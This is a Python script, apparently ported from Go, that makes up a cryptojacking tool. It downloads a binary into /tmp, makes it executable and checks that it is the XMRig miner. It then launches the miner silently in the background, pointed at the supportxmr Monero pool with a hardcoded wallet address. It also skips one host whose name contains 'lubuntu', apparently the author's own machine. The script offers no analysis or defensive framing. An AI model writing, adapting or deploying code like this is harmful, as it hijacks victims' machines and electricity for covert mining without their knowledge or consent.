import subprocess
import requests
import os

def raw(link):

    try:
        r = requests.get(link, timeout=5, verify=False, allow_redirects=True)
        err_get = None
    except Exception as e:
        r = None
        err_get = e

    print(err_get)

    if err_get is None:

        try:
            with open("/tmp/writebackk", "wb") as f:
                f.write(r.content)
                f.close()
                os.chmod('/tmp/writebackk', 777) 

            # fmt.Println(vkzmn_by)

        except Exception as e:
            print(e)



def uname_n():

    try:
        out = subprocess.check_output(["uname", "-n"], stderr=subprocess.STDOUT)
    except Exception:
        return ""

    return out.decode("utf-8", errors="replace").strip()


def uname():
    amd_64 = "x86_64"
    arm_64 = "aarch64"

    try:
        out = subprocess.check_output(["uname", "-m"], stderr=subprocess.STDOUT)
    except Exception:
        return "null_arch"

    arch_str = out.decode("utf-8", errors="replace")

    # fmt.Println(arch_str)

    if amd_64 in arch_str:
        return "amd_64"

    if arm_64 in arch_str:
        return "arm_64"

    return "null_arch"


def ck():

    vk_ok = 0

    v = subprocess.run(["sh", "-c", "/tmp/./writebackk -V"],
                       capture_output=True, text=True)

    if v.returncode == 0:

        o_str = v.stdout + v.stderr

        # fmt.Println(o_str)

        if "XMRig" in o_str:
            if "built" in o_str:
                if "hwloc" in o_str:

                    vk_ok = 1

#                    print("vkzmn sucess down ok")

                    return "ck ok"

    
    return ""


def exec_vk():

    pool = [
        "--url pool.supportxmr.com:80",
    ]

    for i in range(1):
        user = "--user  4Ary8uo817nZAjKXPtgRLf1XUVn1KXUp5WDBUrjDfctwGpirSoxKqBNRnRsgp7ha5vGxXD2u8maGMTezRzjaXrizTp2xYFy"
        pass_ = "--pass  atila"
        dl = "--donate-level  1"

        config = f"{pool[i]} {user} {pass_} {dl}  & "

        # vk := exec.Command("sh", "-c", "cd /tmp ;  ./writebackk " + config)
        vk_cmd = "cd /tmp ;  ./writebackk " + config

        ret_n = uname_n()
        if "lubuntu" in ret_n:
            print("not miner in machine  by user  atila_logical")
            return

        # go vk.Start() -> Popen nao bloqueia
        subprocess.Popen(["sh", "-c", vk_cmd])
